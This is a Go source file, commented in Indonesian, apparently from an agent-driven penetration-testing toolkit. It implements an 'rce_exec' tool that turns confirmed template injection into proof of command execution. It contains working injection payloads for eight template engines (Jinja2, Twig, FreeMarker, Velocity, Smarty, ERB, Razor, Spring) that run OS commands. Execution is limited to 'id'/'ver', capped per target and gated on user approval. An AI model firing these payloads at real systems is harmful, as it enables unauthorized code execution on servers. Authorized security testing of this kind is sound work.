package tools

// rce_exec — eskalasi SSTI terkonfirmasi menjadi bukti eksekusi perintah
// (T6). Melanjutkan rantai ssti_eval (state confirmed/engine) atau URL
// langsung.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Payload DIBANGUN tool dari korpus gadget TETAP per engine (8
//     keluarga: jinja2/twig/freemarker/velocity/smarty/erb/razor/spring);
//     perintah yang dieksekusi HANYA recon tetap: `id` (unix) / `ver`
//     (windows) + canary acak per-run. TIDAK ADA relay perintah arbitrer
//     dari model — bukan metasploit/webshell.
//   - Konfirmasi berlapis: (1) gadget shell → output perintah di antara
//     DUA marker canary acak + signature uid=/gid= (unix) atau versi
//     Windows; gadget argv → signature di body; (2) token payload mentah
//     tidak boleh muncul (anti-echo/debug); (3) baseline nilai jinak
//     tidak boleh memuat signature (argv); (4) verifikasi ulang dengan
//     varian gadget KEDUA + canary baru.
//   - Cap request keras per target; berhenti pada engine pertama yang
//     terkonfirmasi (bukan enumerasi menyeluruh).

import (
	"context"
	"errors"
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// rceExecMaxReqPerTarget: anggaran request per target. Biaya sapuan
	// penuh yang DIJAMIN muat (TestRCEExecCapCoversFullPass menjaga
	// sinkron):
	//
	//	baseline per param     exploitMaxParams              = 8
	//	sapuan satu os         8 param x 8 engine            = 64
	//	verifikasi varian 2    <= 2 per hit                 = 2
	//	---------------------------------------------------------
	//	total                                               = 74
	//
	// Cap 96 menyisakan ruang kepala. os=auto menyapu varian unix dulu
	// lalu varian windows SELAMA anggaran tersisa (best-effort — cap
	// membatasi trafik, bukan menjamin enumerasi; urutan tetap (slice,
	// bukan map) → deterministik).
	rceExecMaxReqPerTarget = 96

	// rceExecReserve: anggaran yang DIPESAN untuk verifikasi varian kedua
	// setelah konfirmasi — tanpa reserve, hit di ujung anggaran selalu
	// gugur.
	rceExecReserve = 4

	// rceExecMaxOutput: potongan output perintah yang disimpan.
	rceExecMaxOutput = 2048

	// rceExecPreviewLen: preview output di Detail/Extra row (bound konteks
	// model).
	rceExecPreviewLen = 500
)

// rceVariant satu varian gadget. build(osName, cmd, canary) → payload;
// cmd selalu perintah recon BARE (id/ver) — pembungkus shell/argv dibangun
// varian sendiri. tokens = fragmen khas payload mentah; kemunculannya di
// body (yang tidak ada di baseline) = refleksi/debug echo → tolak.
type rceVariant struct {
	label  string
	shell  bool // true = perintah di-embed sebagai string shell (mode marker)
	build  func(osName, cmd, canary string) string
	tokens []string
}

// rceEngine satu keluarga engine dengan >= 2 varian gadget — verifikasi
// selalu memakai varian KEDUA (fresh canary), jadi tidak ada engine dengan
// satu gadget.
type rceEngine struct {
	label    string
	variants []rceVariant
}

// rceEngines: korpus TETAP — urutan tetap (determinisme). Hanya perintah
// recon tetap yang di-embed; tidak ada ekspresi yang bisa membawa input
// model.
var rceEngines = []rceEngine{
	{label: "jinja2", variants: []rceVariant{
		{label: "popen-cycler", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("{{cycler.__init__.__globals__.os.popen('%s').read()}}", osName, cmd, canary)
			},
			tokens: []string{"popen", "__globals__", "cycler"}},
		{label: "popen-lipsum", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("{{lipsum.__globals__.os.popen('%s').read()}}", osName, cmd, canary)
			},
			tokens: []string{"popen", "__globals__", "lipsum"}},
	}},
	{label: "twig", variants: []rceVariant{
		{label: "filter-system", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("{{['%s']|filter('system')}}", osName, cmd, canary)
			},
			tokens: []string{"|filter(", "'system'"}},
		{label: "map-system", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("{{['%s']|map('system')}}", osName, cmd, canary)
			},
			tokens: []string{"|map(", "'system'"}},
	}},
	{label: "freemarker", variants: []rceVariant{
		{label: "execute-new", shell: false,
			build: func(osName, cmd, canary string) string {
				return fmt.Sprintf("<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"%s\")}", rceArgvCmd(osName, cmd))
			},
			tokens: []string{"?new()", "freemarker.template.utility.Execute"}},
		{label: "execute-direct", shell: false,
			build: func(osName, cmd, canary string) string {
				return fmt.Sprintf("${\"freemarker.template.utility.Execute\"?new()(\"%s\")}", rceArgvCmd(osName, cmd))
			},
			tokens: []string{"?new()", "freemarker.template.utility.Execute"}},
	}},
	{label: "velocity", variants: []rceVariant{
		{label: "runtime-scanner", shell: false,
			build: func(osName, cmd, canary string) string {
				// Scanner delimiter "\A" (double-quoted → Velocity meng-unescape
				// \\ → \A; regex "awal input" = baca seluruh output).
				return "#set($x='')#set($rt=$x.class.forName('java.lang.Runtime').getRuntime())" +
					"#set($p=$rt.exec('" + rceArgvCmd(osName, cmd) + "'))#set($sc=$p.getInputStream())" +
					"#set($s=$x.class.forName('java.util.Scanner').getConstructor($x.class.forName('java.io.InputStream')).newInstance($sc))" +
					"#set($s.useDelimiter(\"\\\\A\"))$s.next()"
			},
			tokens: []string{"java.lang.Runtime", ".exec("}},
		{label: "class-inspect", shell: false,
			build: func(osName, cmd, canary string) string {
				return "#set($rt=$class.inspect('java.lang.Runtime').type.getRuntime())" +
					"#set($p=$rt.exec('" + rceArgvCmd(osName, cmd) + "'))" +
					"#set($s=$class.inspect('java.util.Scanner').type.getConstructor($class.inspect('java.io.InputStream').type).newInstance($p.getInputStream()))" +
					"#set($s.useDelimiter(\"\\\\A\"))$s.next()"
			},
			tokens: []string{"$class.inspect", ".exec("}},
	}},
	{label: "smarty", variants: []rceVariant{
		{label: "system", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("{system('%s')}", osName, cmd, canary)
			},
			tokens: []string{"{system("}},
		{label: "passthru", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("{passthru('%s')}", osName, cmd, canary)
			},
			tokens: []string{"{passthru("}},
	}},
	{label: "erb", variants: []rceVariant{
		{label: "system", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("<%%= system('%s') %%>", osName, cmd, canary)
			},
			tokens: []string{"system('"}},
		{label: "io-popen", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("<%%= IO.popen('%s').read %%>", osName, cmd, canary)
			},
			tokens: []string{"IO.popen("}},
		{label: "backtick", shell: true,
			build: func(osName, cmd, canary string) string {
				return rceShellPayload("<%%= `%s` %%>", osName, cmd, canary)
			},
			tokens: []string{"<%= `"}},
	}},
	{label: "razor", variants: []rceVariant{
		{label: "startinfo-sh", shell: true,
			build: func(osName, cmd, canary string) string {
				if osName == "windows" {
					return fmt.Sprintf("@{var p=new System.Diagnostics.ProcessStartInfo(\"cmd.exe\",\"/c %s\");p.RedirectStandardOutput=true;p.UseShellExecute=false;var q=System.Diagnostics.Process.Start(p);@q.StandardOutput.ReadToEnd()}",
						"echo "+canary+"&"+cmd+"&echo "+canary)
				}
				return fmt.Sprintf("@{var p=new System.Diagnostics.ProcessStartInfo(\"/bin/sh\",\"-c \\\"%s\\\"\");p.RedirectStandardOutput=true;p.UseShellExecute=false;var q=System.Diagnostics.Process.Start(p);@q.StandardOutput.ReadToEnd()}",
					"echo "+canary+"; "+cmd+"; echo "+canary)
			},
			tokens: []string{"ProcessStartInfo", "System.Diagnostics.Process"}},
		{label: "startinfo-argv", shell: false,
			build: func(osName, cmd, canary string) string {
				if osName == "windows" {
					return fmt.Sprintf("@{var p=new System.Diagnostics.ProcessStartInfo(\"cmd.exe\",\"/c %s\");p.RedirectStandardOutput=true;p.UseShellExecute=false;var q=System.Diagnostics.Process.Start(p);@q.StandardOutput.ReadToEnd()}", cmd)
				}
				return fmt.Sprintf("@{var p=new System.Diagnostics.ProcessStartInfo(\"%s\");p.RedirectStandardOutput=true;p.UseShellExecute=false;var q=System.Diagnostics.Process.Start(p);@q.StandardOutput.ReadToEnd()}", cmd)
			},
			tokens: []string{"ProcessStartInfo"}},
	}},
	{label: "spring", variants: []rceVariant{
		{label: "processbuilder", shell: false,
			build: func(osName, cmd, canary string) string {
				if osName == "windows" {
					return fmt.Sprintf("${{new java.util.Scanner(new java.lang.ProcessBuilder(\"cmd.exe\",\"/c\",\"%s\").start().getInputStream()).useDelimiter(\"\\\\A\").next()}}", cmd)
				}
				return fmt.Sprintf("${{new java.util.Scanner(new java.lang.ProcessBuilder(\"%s\").start().getInputStream()).useDelimiter(\"\\\\A\").next()}}", cmd)
			},
			tokens: []string{"ProcessBuilder", "java.util.Scanner"}},
		{label: "processbuilder-array", shell: false,
			build: func(osName, cmd, canary string) string {
				if osName == "windows" {
					return fmt.Sprintf("${{new java.util.Scanner(new java.lang.ProcessBuilder(new java.lang.String[]{\"cmd.exe\",\"/c\",\"%s\"}).start().getInputStream()).useDelimiter(\"\\\\A\").next()}}", cmd)
				}
				return fmt.Sprintf("${{new java.util.Scanner(new java.lang.ProcessBuilder(new java.lang.String[]{\"%s\"}).start().getInputStream()).useDelimiter(\"\\\\A\").next()}}", cmd)
			},
			tokens: []string{"ProcessBuilder", "java.lang.String[]"}},
	}},
}

// rceEngineNames daftar label engine (untuk validasi param `engines`).
func rceEngineNames() []string {
	out := make([]string, 0, len(rceEngines))
	for _, e := range rceEngines {
		out = append(out, e.label)
	}
	return out
}

// rceReconCmd perintah recon tetap per OS — satu-satunya perintah yang
// pernah dieksekusi.
func rceReconCmd(osName string) string {
	if osName == "windows" {
		return "ver"
	}
	return "id"
}

// rceShellPayload membungkus perintah recon dengan marker canary untuk
// gadget shell: unix "echo C; <cmd>; echo C", windows "echo C&<cmd>&echo C".
// tmpl memuat tepat satu %s (perintah shell penuh).
func rceShellPayload(tmpl, osName, cmd, canary string) string {
	sep := "; "
	if osName == "windows" {
		sep = "&"
	}
	return fmt.Sprintf(tmpl, "echo "+canary+sep+cmd+sep+"echo "+canary)
}

// rceArgvCmd membungkus perintah recon bare untuk executor argv: `ver`
// adalah builtin cmd, jadi varian windows memakai `cmd.exe /c ver`.
func rceArgvCmd(osName, cmd string) string {
	if osName == "windows" {
		return "cmd.exe /c " + cmd
	}
	return cmd
}

// RCEExec membuat tool `rce_exec`.
func RCEExec() *registry.Tool {
	return &registry.Tool{
		Name:        "rce_exec",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "cmd_output"},
		MaxTargets:  exploitMaxTargets,
		Description: "Escalate a confirmed template/expression injection to PROVEN command execution on user-approved URLs using a fixed per-engine gadget corpus (jinja2, twig, freemarker, velocity, smarty, erb, razor, spring) and exactly two fixed recon commands (id / ver) with random echo canaries. A hit must show the command output between per-run markers (shell gadgets) or the uid=/Windows-version signature absent from a benign baseline (argv gadgets), with raw payload tokens absent (anti-echo), and must be re-verified by a second gadget variant with a fresh canary. No arbitrary commands; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s), http(s)://host/path?param=value (user-defined targets only); may reference a previous task with task:<task_id> (e.g. ssti_eval confirmed/engine rows)"},
			{Name: "engines", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset of engine gadgets: jinja2,twig,freemarker,velocity,smarty,erb,razor,spring. Default: all eight"},
			{Name: "os", Type: registry.ParamEnum, Enum: []string{"auto", "unix", "windows"}, Default: "auto",
				Description: "Which fixed recon command to run: auto (unix sweep first, then windows while budget lasts), unix (id), or windows (ver)"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated injection points (query parameter names) to focus on; names not present in the URL are added as new query params. Default: every query param in the URL (max 8)"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runRCEExec,
	}
}

// rceExecResult satu baris artifact rce_exec.jsonl.
type rceExecResult struct {
	Target   string `json:"target"`
	Param    string `json:"param,omitempty"`
	Engine   string `json:"engine,omitempty"`
	Gadget   string `json:"gadget,omitempty"`
	Verify   string `json:"verify_gadget,omitempty"`
	OS       string `json:"os,omitempty"`
	Command  string `json:"command,omitempty"`
	Output   string `json:"output,omitempty"`
	Evidence string `json:"evidence,omitempty"`
	Requests int    `json:"requests"`
	Note     string `json:"note,omitempty"`
}

type rceExecOutcome struct {
	result   rceExecResult
	rows     []registry.Row
	counters map[string]int64
}

func runRCEExec(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	engineFilter, err := exploitSubset(strParam(in.Params, "engines", ""), rceEngineNames())
	if err != nil {
		return registry.Output{}, err
	}
	osMode := strings.ToLower(strParam(in.Params, "os", "auto"))
	switch osMode {
	case "auto", "unix", "windows":
	default:
		return registry.Output{}, fmt.Errorf("os %q tidak dikenal (auto,unix,windows)", osMode)
	}
	focus := exploitFocusParams(strParam(in.Params, "params", ""))

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []rceExecResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := rceExecOne(ctx, client, target, focus, osMode, engineFilter)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Engine != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed RCE @ %s (param=%s engine=%s gadget=%s os=%s)",
				oc.result.Target, oc.result.Param, oc.result.Engine, oc.result.Gadget, oc.result.OS))
		}
		if oc.result.Output != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("output `%s` @ %s: %s", oc.result.Command, oc.result.Target, exploitPrintable(oc.result.Output, rceExecPreviewLen)))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada eksekusi perintah yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: korpus gadget TETAP per engine (jinja2/twig/freemarker/velocity/smarty/erb/razor/spring); perintah eksekusi HANYA recon tetap `id`/`ver` dengan canary acak per-run — tidak ada relay perintah dari model",
		fmt.Sprintf("cap keras %d request/target (%d dipesan untuk verifikasi varian kedua), %d target — server kebal berhenti saat cap", rceExecMaxReqPerTarget, rceExecReserve, exploitMaxTargets),
		"konfirmasi berlapis: output di antara DUA marker canary (gadget shell) atau signature uid=/versi Windows di body yang tidak ada di baseline (gadget argv); token payload mentah tidak boleh muncul (anti-echo/debug)",
		"verifikasi: varian gadget KEDUA + canary baru harus juga mengeksekusi — hit tanpa verifikasi tidak dilaporkan",
		"os=auto menyapu varian unix dulu, lalu varian windows selama anggaran tersisa (best-effort di bawah cap)",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "rce_exec.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis rce_exec.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "rce_exec.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "rce_exec", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// rceExecOne memproses satu target: baseline per param → sapuan
// os × param × engine (varian 1) → hit diverifikasi varian kedua dengan
// canary baru → baris confirmed + cmd_output. Deterministik: urutan param
// terurut, urutan engine/varian tetap.
func rceExecOne(ctx context.Context, c *vulnClient, target string, focus []string, osMode string, engineFilter map[string]bool) rceExecOutcome {
	oc := rceExecOutcome{counters: map[string]int64{}}
	oc.result = rceExecResult{Target: target}
	used := 0
	finish := func() rceExecOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) rceExecOutcome {
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	params := exploitParamNames(target)
	if len(focus) > 0 {
		params = focus
	}
	if len(params) == 0 {
		oc.counters["skipped_no_params"]++
		note("tidak ada query param di URL — sebutkan `params` untuk menargetkan nama param")
		return finish()
	}

	// Baseline per param (nilai jinak "1"): liveness + bukti halaman tidak
	// memuat signature perintah tanpa payload (gate argv).
	baselines := map[string]string{}
	failed := 0
	for _, p := range params {
		_, _, body, err := exploitFetch(ctx, c, injectParam(target, p, "1"), &used, rceExecMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			break
		}
		if err != nil {
			failed++
			continue
		}
		baselines[p] = body
	}
	if len(baselines) == 0 {
		return fail("baseline tidak dapat diambil untuk semua param (target mati/timeout?)")
	}
	if failed > 0 {
		oc.counters["baseline_errors"] += int64(failed)
		note(fmt.Sprintf("%d dari %d baseline gagal diambil — param itu dilewati", failed, len(params)))
	}

	// Sapuan os: auto = unix dulu, lalu windows (selama anggaran tersisa).
	passes := []string{osMode}
	if osMode == "auto" {
		passes = []string{"unix", "windows"}
	}
	confirmCap := rceExecMaxReqPerTarget - rceExecReserve

	confirmed, exhausted := false, false
	unverified := 0
scan:
	for _, passOS := range passes {
		cmd := rceReconCmd(passOS)
		for _, p := range params {
			base, ok := baselines[p]
			if !ok {
				continue
			}
			for ei := range rceEngines {
				eng := &rceEngines[ei]
				if !engineFilter[eng.label] {
					continue
				}
				v1 := &eng.variants[0]
				canary := exploitCanary()
				u := injectParam(target, p, v1.build(passOS, cmd, canary))
				_, _, body, err := exploitFetch(ctx, c, u, &used, confirmCap)
				if errors.Is(err, errExploitBudget) {
					exhausted = true
					break scan
				}
				if err != nil {
					continue
				}
				out, hit := rceMatch(v1, passOS, body, base, canary)
				if !hit {
					continue
				}

				// Verifikasi: varian kedua (maks 2) + canary baru — hit
				// tanpa verifikasi tidak pernah dilaporkan.
				verified := false
				var verifyGadget string
				for vi := 1; vi < len(eng.variants) && vi <= 2; vi++ {
					vv := &eng.variants[vi]
					canary2 := exploitCanary()
					u2 := injectParam(target, p, vv.build(passOS, cmd, canary2))
					_, _, body2, err2 := exploitFetch(ctx, c, u2, &used, rceExecMaxReqPerTarget)
					if errors.Is(err2, errExploitBudget) {
						note("verifikasi varian kedua terpotong: anggaran request habis")
						break
					}
					if err2 != nil {
						continue
					}
					if out2, ok2 := rceMatch(vv, passOS, body2, base, canary2); ok2 {
						verified, verifyGadget, out = true, vv.label, out2
						break
					}
				}
				if !verified {
					unverified++
					continue
				}

				confirmed = true
				oc.result.Param = p
				oc.result.Engine = eng.label
				oc.result.Gadget = v1.label
				oc.result.Verify = verifyGadget
				oc.result.OS = passOS
				oc.result.Command = cmd
				oc.result.Output = out
				oc.result.Evidence = fmt.Sprintf("gadget %q (engine %s) mengeksekusi `%s` — output cocok signature dan terverifikasi gadget %q + canary baru",
					v1.label, eng.label, cmd, verifyGadget)
				oc.counters["confirmed"]++
				oc.rows = append(oc.rows, registry.Row{
					Target: u, State: "confirmed",
					Detail: sanitizeDetail(fmt.Sprintf("RCE: engine %s gadget %q di param %q — %s", eng.label, v1.label, p, oc.result.Evidence)),
					Extra:  extraJSON(map[string]any{"param": p, "engine": eng.label, "gadget": v1.label, "verify_gadget": verifyGadget, "os": passOS}),
				})
				oc.counters["cmd_output"]++
				oc.rows = append(oc.rows, registry.Row{
					Target: u, State: "cmd_output",
					Detail: sanitizeDetail(fmt.Sprintf("output `%s` (%s): %s", cmd, passOS, exploitPrintable(out, rceExecPreviewLen))),
					Extra:  extraJSON(map[string]any{"os": passOS, "command": cmd, "engine": eng.label, "output": exploitPrintable(out, rceExecPreviewLen)}),
				})
				break scan
			}
		}
	}

	if unverified > 0 {
		oc.counters["unverified_hits"] += int64(unverified)
		note(fmt.Sprintf("%d hit gugur verifikasi varian kedua (canary baru) — tidak dilaporkan", unverified))
	}
	if !confirmed && exhausted {
		note("anggaran request habis sebelum konfirmasi — cakupan terbatas")
	}
	return finish()
}

// rceMatch memeriksa satu respons terhadap satu varian gadget. Gerbang
// berlapis: token payload mentah tidak boleh muncul (kecuali sudah ada di
// baseline — halaman yang memang memuat kata itu), bentuk `echo <canary>`
// mentah ditolak (gadget shell), lalu signature output perintah.
func rceMatch(v *rceVariant, osName, body, baseline, canary string) (string, bool) {
	if exploitTokensReflected(body, v.tokens, baseline) {
		return "", false
	}
	if v.shell {
		win, ok := markerExtract(body, canary, canary, rceExecMaxOutput)
		if !ok {
			return "", false
		}
		if cmdEchoReflected(body, canary) {
			return "", false
		}
		win = strings.TrimSpace(exploitPrintable(win, rceExecMaxOutput))
		if !rceSigOK(osName, win) {
			return "", false
		}
		return win, true
	}
	// Gadget argv: tanpa marker — signature di body, dan baseline harus
	// tidak memuat signature yang sama (halaman statis dengan uid= di
	// dokumentasi tidak lolos).
	if !rceSigOK(osName, body) || rceSigOK(osName, baseline) {
		return "", false
	}
	sig := "uid="
	if osName == "windows" {
		sig = "microsoft windows [version"
	}
	if line, ok := exploitSigLine(body, sig, rceExecMaxOutput); ok {
		return line, true
	}
	return "", false
}

// rceSigOK: signature output perintah recon per OS.
func rceSigOK(osName, s string) bool {
	if osName == "windows" {
		return cmdHasVerOutput(s)
	}
	return cmdHasIDOutput(s)
}
